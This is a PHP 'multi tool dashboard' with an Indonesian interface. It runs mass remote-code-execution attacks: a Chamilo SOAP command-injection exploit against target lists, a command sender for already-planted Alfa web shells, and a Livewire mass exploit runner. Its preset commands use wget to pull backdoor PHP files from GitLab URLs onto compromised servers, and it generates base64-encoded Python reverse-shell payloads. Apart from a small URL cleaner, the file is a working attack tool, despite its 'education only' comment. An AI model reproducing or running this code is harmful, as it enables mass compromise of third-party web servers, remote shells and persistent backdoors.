<?php
// index.php - All-in-One Tools: URL Cleaner, Chamilo RCE, Perl Alfa Sender, Livewire Mass RCE (Livepyre integration)
// HANYA UNTUK EDUKASI & PENGUJIAN LEGAL

ob_start(); // Mulai buffering untuk kontrol output

error_reporting(0);
set_time_limit(300);          // 5 menit, sesuaikan jika perlu
ini_set('max_execution_time', 300);

$tool = $_GET['tool'] ?? 'menu';
$results = [];

// --- Fungsi Chamilo RCE ---
function execute_exploit($url, $command) {
    $url = rtrim(trim($url), '/');
    $endpoint = $url . "/main/webservices/additional_webservices.php";
   
    $payload = '<?xml version="1.0" encoding="UTF-8"?>
    <SOAP-ENV:Envelope xmlns:SOAP-ENV="http://schemas.xmlsoap.org/soap/envelope/" xmlns:ns1="'.$url.'" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:ns2="http://xml.apache.org/xml-soap" xmlns:SOAP-ENC="http://schemas.xmlsoap.org/soap/encoding/" SOAP-ENV:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
        <SOAP-ENV:Body>
            <ns1:wsConvertPpt>
                <param0 xsi:type="ns2:Map">
                    <item><key xsi:type="xsd:string">file_data</key><value xsi:type="xsd:string"></value></item>
                    <item><key xsi:type="xsd:string">file_name</key><value xsi:type="xsd:string">`{}`.pptx\'|" |'.$command.'||a #</value></item>
                    <item><key xsi:type="xsd:string">service_ppt2lp_size</key><value xsi:type="xsd:string">720x540</value></item>
                </param0>
            </ns1:wsConvertPpt>
        </SOAP-ENV:Body>
    </SOAP-ENV:Envelope>';
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $endpoint);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array('Content-Type: text/xml; charset=utf-8'));
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($ch, CURLOPT_TIMEOUT, 30);
   
    $response = curl_exec($ch);
    curl_close($ch);
    if ($response && strpos($response, 'wsConvertPptResponse') !== false) {
        preg_match('/<return xsi:type="xsd:string">(.*?)<\/return>/s', $response, $matches);
        return $matches[1] ? htmlspecialchars($matches[1]) : "Success (No Output)";
    }
    return false;
}

// Backdoor upload commands
$v1_file = "config.inc.php";
$v1_git = "https://gitlab.com/nothing-imposible/posible/-/raw/main/terbaru1.php";
$auto_upload_cmd = "wget $v1_git -O $v1_file";
$v2_file = "config-includes.php";
$v2_git = "https://gitlab.com/goodsyall/every-good/-/raw/main/config-includes.php";
$auto_upload_byp = "wget $v2_git -O $v2_file";
$v3_file = "file-media.php";
$v3_git = "https://gitlab.com/goodsyall/every-good/-/raw/main/file-media.php";
$auto_upload_v3 = "wget $v3_git -O $v3_file";

// Python RevShell Generator
$revshell_ip = $_POST['ip_input'] ?? '';
$revshell_port = $_POST['port_input'] ?? '';
$revshell_payload = '';
if (!empty($revshell_ip) && !empty($revshell_port)) {
    $rawCode = 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("' . $revshell_ip . '",' . $revshell_port . '));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("sh")';
    $encoded = base64_encode($rawCode);
    $revshell_payload = 'python3 -c "import base64; exec(base64.b64decode(\'' . $encoded . '\'))"';
}

// --- Logika Tools ---
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if ($tool === 'urlclean') {
        $input = $_POST['urls'] ?? '';
        $lines = explode("\n", str_replace("\r", "", $input));
        foreach ($lines as $line) {
            $line = trim($line);
            if (empty($line)) continue;
            if (preg_match('/https?:\/\/[^"\s,]+/', $line, $matches)) {
                $url = $matches[0];
                $patterns = ['/index\.php.*/', '/index\/.*/'];
                $cleanUrl = preg_replace($patterns, '', $url);
                $cleanUrl = rtrim($cleanUrl, '/');
                $results[] = $cleanUrl;
            }
        }
        $results = array_unique($results);
        sort($results);
    } elseif ($tool === 'chamilo') {
        $urls = explode("\n", $_POST['urls']);
        $final_cmd = !empty($_POST['manual_cmd']) ? $_POST['manual_cmd'] : $_POST['default_cmd'];
        foreach ($urls as $url) {
            $url = trim($url);
            if (empty($url)) continue;
            $res = execute_exploit($url, $final_cmd);
            if ($res) {
                $results[] = [
                    'target' => $url,
                    'status' => 'VULNERABLE',
                    'output' => $res
                ];
                file_put_contents("output_chamilo.txt", "VULN: $url - Command: $final_cmd\n", FILE_APPEND);
                if (preg_match('/-O\s+([^\s]+)/', $final_cmd, $match_file)) {
                    $detected_file = $match_file[1];
                    $shell_url = rtrim($url, '/') . "/main/inc/lib/ppt2png/" . $detected_file;
                    $results[count($results)-1]['shell_url'] = $shell_url;
                }
            } else {
                $results[] = [
                    'target' => $url,
                    'status' => 'NOT VULNERABLE / NO RESPONSE',
                    'output' => ''
                ];
            }
        }
    } elseif ($tool === 'perlalFa') {
        $urls_raw = trim($_POST['urls']);
        $cmd_raw = trim($_POST['manual_cmd'] ?? $_POST['cmd'] ?? $_POST['default_cmd'] ?? '');
        $urls = preg_split('/\r\n|\r|\n|[,;]/', $urls_raw, -1, PREG_SPLIT_NO_EMPTY);
        $urls = array_map('trim', $urls);
        $urls = array_filter($urls, function($u) { return filter_var($u, FILTER_VALIDATE_URL); });
        if (empty($urls)) {
            $results[] = "<span style='color:#ff5555'>[ERROR] Tidak ada URL valid.</span>";
        } else if (empty($cmd_raw)) {
            $results[] = "<span style='color:#ff5555'>[ERROR] Command kosong.</span>";
        } else {
            $check_string = "CHECK_ALFA_SHELL_2025";
            $check_b64 = base64_encode($check_string);
            $cmd_b64 = base64_encode($cmd_raw);
            foreach ($urls as $url) {
                $ch = curl_init();
                curl_setopt($ch, CURLOPT_URL, $url);
                curl_setopt($ch, CURLOPT_POST, true);
                curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query(['check' => $check_b64, 'cmd' => $cmd_b64]));
                curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($ch, CURLOPT_TIMEOUT, 45);
                curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 20);
                curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
                curl_setopt($ch, CURLOPT_FOLLOWLOCATION, true);
                curl_setopt($ch, CURLOPT_USERAGENT, 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36');
                $response = curl_exec($ch);
                $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_close($ch);
                $clean_output = $response ?: "No response / Timeout";
                $clean_output = preg_replace('/^.*?<pre>/s', '', $clean_output);
                $clean_output = preg_replace('/<\/pre>.*$/s', '', $clean_output);
                $clean_output = trim($clean_output);
                $clean_output = htmlspecialchars($clean_output);
                $status = (strpos($response, $check_string) !== false)
                    ? "<span style='color:#55ff55'>[LIVE]</span>"
                    : "<span style='color:#ff5555'>[FAILED / NO RESPONSE]</span>";
                $results[] = "<div class='mb-3'>
                    <strong>Target:</strong> $url<br>
                    <strong>Status:</strong> $status (HTTP $http_code)<br>
                    <strong>Command:</strong> <code>" . htmlspecialchars($cmd_raw) . "</code><br>
                    <div class='terminal-box mt-2'>" . ($clean_output ?: "No output") . "</div>
                </div>";
            }
        }
    }
}

// --- Proses Livewire Mass blocking ---
if ($_SERVER['REQUEST_METHOD'] === 'POST' && $tool === 'livewire_mass') {
    $mass_urls_raw = trim($_POST['mass_urls'] ?? '');
    $app_key = trim($_POST['app_key'] ?? '');
    $function = trim($_POST['function'] ?? 'system');
    $param = trim($_POST['param'] ?? 'id');
    $debug = isset($_POST['debug']) ? '-d' : '';
    $force = isset($_POST['force']) ? '-F' : '';
    $check = isset($_POST['check']) ? '-c' : '';

    if (empty($mass_urls_raw)) {
        echo "[ERROR] List URL kosong.\n";
    } else {
        $urls = preg_split('/\r\n|\r|\n/', $mass_urls_raw, -1, PREG_SPLIT_NO_EMPTY);
        $urls = array_map('trim', $urls);
        $urls = array_filter($urls, function($u) { return filter_var($u, FILTER_VALIDATE_URL); });

        if (empty($urls)) {
            echo "[ERROR] Tidak ada URL valid di list.\n";
        } else {
            $python_script = escapeshellarg(__DIR__ . '/exploits/Livepyre.py');
            $global_opts = [];
            if ($app_key) $global_opts[] = '-a ' . escapeshellarg($app_key);
            if ($function !== 'system') $global_opts[] = '-f ' . escapeshellarg($function);
            if ($param !== 'id') $global_opts[] = '-p ' . escapeshellarg($param);
            if ($debug) $global_opts[] = $debug;
            if ($force) $global_opts[] = $force;
            if ($check) $global_opts[] = $check;

            echo "[INFO] Memulai mass scan untuk " . count($urls) . " target...\n\n";

            foreach ($urls as $index => $url) {
                echo "=== TARGET #" . ($index + 1) . ": $url ===\n";

                $cmd_parts = ['python3', $python_script, '-u', escapeshellarg($url)];
                $cmd_parts = array_merge($cmd_parts, $global_opts);
                $cmd = implode(' ', $cmd_parts);

                $output = shell_exec($cmd . ' 2>&1');

                if ($output === null || trim($output) === '') {
                    echo "Tidak ada output atau gagal.\n";
                } else {
                    echo $output . "\n";
                }
                echo str_repeat("-", 60) . "\n\n";
                flush(); // Coba tampilkan bertahap jika server support
            }

            echo "[INFO] Mass scan selesai.\n";
        }
    }
    ob_end_flush();
    exit; // Stop render HTML
}
?>

<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Multi Tool Dashboard</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <style>
        body { background: #0f0f0f; color: #e0e0e0; font-family: 'Courier New', monospace; padding: 20px; }
        .card { background: #181818; border: 1px solid #333; margin-bottom: 20px; }
        .form-control, .form-select { background: #121212; border: 1px solid #444; color: #00ff00; }
        .form-control:focus, .form-select:focus { background: #121212; color: #00ff00; border-color: #d9434e; box-shadow: none; }
        label { color: #ffd700; font-weight: bold; margin-bottom: 5px; }
        .btn-exe { background: #d9434e; color: #fff; font-weight: bold; border: none; }
        .btn-exe:hover { background: #b8323c; }
        .terminal-box { background: #000; border-left: 4px solid #00ff00; padding: 15px; color: #00ff00; font-size: 0.9rem; min-height: 200px; max-height: 500px; overflow-y: auto; white-space: pre-wrap; word-break: break-all; }
        .text-gold { color: #ffd700; }
        .nav-link { color: #ffd700 !important; }
        .nav-link.active { background: #d9434e !important; color: #fff !important; }
        .gen-section { border: 1px dashed #444; padding: 15px; border-radius: 5px; background: #111; margin-bottom: 20px; }
        ::-webkit-scrollbar { width: 5px; }
        ::-webkit-scrollbar-thumb { background: #444; }
    </style>
</head>
<body>
    <div class="container">
        <h2 class="text-gold mb-4 text-center">MULTI TOOL DASHBOARD</h2>

        <ul class="nav nav-pills mb-4 justify-content-center">
            <li class="nav-item"><a class="nav-link <?= $tool === 'menu' ? 'active' : '' ?>" href="?tool=menu">MENU</a></li>
            <li class="nav-item"><a class="nav-link <?= $tool === 'urlclean' ? 'active' : '' ?>" href="?tool=urlclean">URL Cleaner</a></li>
            <li class="nav-item"><a class="nav-link <?= $tool === 'chamilo' ? 'active' : '' ?>" href="?tool=chamilo">Chamilo RCE</a></li>
            <li class="nav-item"><a class="nav-link <?= $tool === 'perlalFa' ? 'active' : '' ?>" href="?tool=perlalFa">Perl Alfa Sender</a></li>
            <li class="nav-item"><a class="nav-link <?= $tool === 'livewire_mass' ? 'active' : '' ?>" href="?tool=livewire_mass">Livewire Mass RCE</a></li>
        </ul>

        <?php if ($tool === 'menu'): ?>
            <div class="card p-5 text-center">
                <h4 class="text-gold">Selamat datang di Multi Tool</h4>
                <p class="text-muted">Pilih tool di atas untuk mulai bekerja.</p>
            </div>

        <?php elseif ($tool === 'urlclean'): ?>
            <div class="card p-4">
                <form method="POST">
                    <div class="mb-3">
                        <label for="urls">INPUT LIST URL (bisa format CSV atau mentah):</label>
                        <textarea name="urls" class="form-control" rows="10" placeholder="Contoh: 117,&quot;https://site.com/index.php/page...&quot;" required><?= htmlspecialchars($_POST['urls'] ?? '') ?></textarea>
                    </div>
                    <button type="submit" class="btn btn-exe w-100">BERSIHKAN LIST</button>
                </form>
            </div>
            <?php if (!empty($results)): ?>
                <div class="card p-4 mt-4">
                    <div class="d-flex justify-content-between align-items-center mb-3">
                        <label>HASIL PEMBERSIHAN (<?= count($results) ?> Unik):</label>
                        <button onclick="copyToClipboard()" class="btn btn-outline-light btn-sm">Copy All</button>
                    </div>
                    <div class="terminal-box" id="resultContent"><?php
                        foreach ($results as $res) echo htmlspecialchars($res) . "\n";
                    ?></div>
                </div>
            <?php endif; ?>

        <?php elseif ($tool === 'chamilo'): ?>
            <div class="card p-4">
                <form method="POST">
                    <div class="row">
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label for="urls">List Target Chamilo URL (satu per baris):</label>
                                <textarea name="urls" class="form-control" rows="8" placeholder="https://target.com" required><?= htmlspecialchars($_POST['urls'] ?? '') ?></textarea>
                            </div>
                        </div>
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label>Default Command / Auto Upload</label>
                                <select name="default_cmd" class="form-select" onchange="document.getElementById('manual_cmd').value = this.value;">
                                    <option value="" disabled selected>Pilih Default</option>
                                    <option value="ls">Linux: ls</option>
                                    <option value="uname -a">Linux: uname -a</option>
                                    <option value="<?= htmlspecialchars($auto_upload_cmd) ?>">Auto: Wget Upload (V1)</option>
                                    <option value="<?= htmlspecialchars($auto_upload_byp) ?>">Auto: Bypass Upload (V2)</option>
                                    <option value="<?= htmlspecialchars($auto_upload_v3) ?>">Auto: V3 Upload (V3)</option>
                                </select>
                            </div>
                            <div class="mb-3">
                                <label>Manual Command (Override):</label>
                                <input type="text" name="manual_cmd" id="manual_cmd" class="form-control" placeholder="e.g. ls -la" value="<?= htmlspecialchars($_POST['manual_cmd'] ?? '') ?>">
                            </div>
                        </div>
                    </div>
                    <div class="gen-section mt-4">
                        <h5 class="text-gold">Python RevShell Generator</h5>
                        <div class="row">
                            <div class="col-md-6">
                                <label for="ip_input">Your IP / VPS IP:</label>
                                <input type="text" id="ip_input" class="form-control" placeholder="e.g. 192.168.1.100">
                            </div>
                            <div class="col-md-6">
                                <label for="port_input">Port Listener:</label>
                                <input type="text" id="port_input" class="form-control" placeholder="e.g. 4444">
                            </div>
                        </div>
                        <button type="button" class="btn btn-exe mt-3" onclick="generateAndApply()">Generate & Apply Payload</button>
                    </div>
                    <div class="text-center mt-4">
                        <button type="submit" class="btn btn-exe">START SCANNING</button>
                    </div>
                </form>
            </div>
            <?php if (!empty($results)): ?>
                <div class="card p-4 mt-4">
                    <h4 class="text-gold">Scan Results</h4>
                    <?php foreach ($results as $res): ?>
                        <div class="mb-3">
                            <strong>Target:</strong> <?= htmlspecialchars($res['target']) ?><br>
                            <strong>Status:</strong> <?= $res['status'] === 'VULNERABLE' ? '<span style="color:#ff5555">VULNERABLE</span>' : '<span style="color:#55ff55">NOT VULNERABLE</span>' ?><br>
                            <div class="terminal-box"><?= $res['output'] ?></div>
                            <?php if (isset($res['shell_url'])): ?>
                                <div>Direct Link: <a href="<?= htmlspecialchars($res['shell_url']) ?>" target="_blank" class="shell-link"><?= htmlspecialchars($res['shell_url']) ?></a></div>
                            <?php endif; ?>
                        </div>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>

        <?php elseif ($tool === 'perlalFa'): ?>
            <div class="card p-4">
                <form method="POST">
                    <div class="row">
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label for="urls">List Target Alfa Rce URL (satu per baris):</label>
                                <textarea name="urls" class="form-control" rows="8" placeholder="https://www.sritw.org/.../perl. alfa" required><?= htmlspecialchars($_POST['urls'] ?? '') ?></textarea>
                            </div>
                        </div>
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label>Default Command / Auto Upload</label>
                                <select name="default_cmd" class="form-select" onchange="document.getElementById('manual_cmd').value = this.value;">
                                    <option value="" disabled selected>Pilih Default</option>
                                    <option value="ls">Linux: ls</option>
                                    <option value="uname -a">Linux: uname -a</option>
                                    <option value="<?= htmlspecialchars($auto_upload_cmd) ?>">Auto: Wget Upload (V1)</option>
                                    <option value="<?= htmlspecialchars($auto_upload_byp) ?>">Auto: Bypass Upload (V2)</option>
                                    <option value="<?= htmlspecialchars($auto_upload_v3) ?>">Auto: V3 Upload (V3)</option>
                                </select>
                            </div>
                            <div class="mb-3">
                                <label>Manual Command (Override):</label>
                                <input type="text" name="manual_cmd" id="manual_cmd" class="form-control" placeholder="e.g. id atau ls -la" value="<?= htmlspecialchars($_POST['manual_cmd'] ?? '') ?>">
                            </div>
                        </div>
                    </div>
                    <div class="gen-section mt-4">
                        <h5 class="text-gold">Python RevShell Generator</h5>
                        <div class="row">
                            <div class="col-md-6">
                                <label for="ip_input">Your IP / VPS IP:</label>
                                <input type="text" id="ip_input" class="form-control" placeholder="e.g. 192.168.1.100">
                            </div>
                            <div class="col-md-6">
                                <label for="port_input">Port Listener:</label>
                                <input type="text" id="port_input" class="form-control" placeholder="e.g. 4444">
                            </div>
                        </div>
                        <button type="button" class="btn btn-exe mt-3" onclick="generateAndApply()">Generate & Apply Payload</button>
                    </div>
                    <div class="text-center mt-4">
                        <button type="submit" class="btn btn-exe">EXECUTE ALL TARGETS</button>
                    </div>
                </form>
            </div>
            <?php if (!empty($results)): ?>
                <div class="card p-4 mt-4">
                    <h4 class="text-gold">Hasil Eksekusi</h4>
                    <?php foreach ($results as $res): ?>
                        <?= $res ?>
                    <?php endforeach; ?>
                </div>
            <?php endif; ?>

        <?php elseif ($tool === 'livewire_mass'): ?>
            <div class="card p-4">
                <h4 class="text-gold mb-3">Livewire Mass RCE (CVE-2025-54068 via Livepyre)</h4>
                <p class="text-muted small">Masukkan list URL (satu per baris). Hasil akan muncul setelah semua proses selesai (bisa lama).</p>

                <form id="livewireMassForm">
                    <div class="mb-3">
                        <label for="mass_urls">List Target URL (satu per baris):</label>
                        <textarea name="mass_urls" class="form-control" rows="10" placeholder="https://target1.com\nhttps://target2.com\nhttps://target3.com" required></textarea>
                    </div>
                    <div class="mb-3">
                        <label for="app_key">APP_KEY (opsional - sama untuk semua):</label>
                        <input type="text" name="app_key" class="form-control" placeholder="base64:xxxxxxxxxxxxxxxxxxxx">
                    </div>
                    <div class="row">
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label for="function">Function (default: system):</label>
                                <input type="text" name="function" class="form-control" value="system">
                            </div>
                        </div>
                        <div class="col-md-6">
                            <div class="mb-3">
                                <label for="param">Parameter/Command (default: id):</label>
                                <input type="text" name="param" class="form-control" value="id">
                            </div>
                        </div>
                    </div>
                    <div class="row mt-3">
                        <div class="col-md-4 form-check">
                            <input class="form-check-input" type="checkbox" name="debug" id="debug_mass">
                            <label class="form-check-label" for="debug_mass">Debug mode (-d)</label>
                        </div>
                        <div class="col-md-4 form-check">
                            <input class="form-check-input" type="checkbox" name="force" id="force_mass">
                            <label class="form-check-label" for="force_mass">Force exploit (-F)</label>
                        </div>
                        <div class="col-md-4 form-check">
                            <input class="form-check-input" type="checkbox" name="check" id="check_mass">
                            <label class="form-check-label" for="check_mass">Check only (-c)</label>
                        </div>
                    </div>
                    <div class="text-center mt-4">
                        <button type="submit" class="btn btn-exe" id="submitMassBtn">JALANKAN MASS EXPLOIT</button>
                    </div>
                </form>

                <div id="livewireMassResultContainer" class="mt-4" style="display:none;">
                    <h5 class="text-gold">Hasil Mass Scan</h5>
                    <div class="terminal-box" id="livewireMassResult">
                        Menunggu proses selesai...
                    </div>
                </div>

                <script>
                    document.getElementById('livewireMassForm').addEventListener('submit', async function(e) {
                        e.preventDefault();
                        const form = this;
                        const submitBtn = document.getElementById('submitMassBtn');
                        const resultDiv = document.getElementById('livewireMassResult');
                        const container = document.getElementById('livewireMassResultContainer');

                        submitBtn.disabled = true;
                        submitBtn.innerHTML = 'Memproses... (jangan tutup halaman)';
                        resultDiv.innerHTML = 'Menjalankan mass exploit Livepyre... tunggu hingga selesai.';
                        container.style.display = 'block';

                        const formData = new FormData(form);
                        formData.append('tool', 'livewire_mass');

                        try {
                            const response = await fetch('', {
                                method: 'POST',
                                body: formData
                            });

                            if (!response.ok) throw new Error('HTTP error ' + response.status);

                            const text = await response.text();
                            resultDiv.innerHTML = '<pre>' + text + '</pre>';
                        } catch (error) {
                            resultDiv.innerHTML = '<span style="color:#ff5555">Error: ' + error.message + '</span>';
                        } finally {
                            submitBtn.disabled = false;
                            submitBtn.innerHTML = 'JALANKAN MASS EXPLOIT';
                        }
                    });
                </script>
            </div>
        <?php endif; ?>
    </div>

    <script>
        function generateAndApply() {
            var ip = document.getElementById('ip_input')?.value;
            var port = document.getElementById('port_input')?.value;
            if (!ip || !port) { alert("Masukkan IP dan Port!"); return; }
            var rawCode = 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("' + ip + '",' + port + '));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn("sh")';
            var encoded = btoa(rawCode);
            var finalPayload = 'python3 -c "import base64; exec(base64.b64decode(\'' + encoded + '\'))"';
            document.getElementById('manual_cmd').value = finalPayload;
        }

        function copyToClipboard() {
            const text = document.getElementById('resultContent')?.innerText || '';
            navigator.clipboard.writeText(text).then(() => alert('Berhasil disalin!'));
        }
    </script>
</body>
</html>
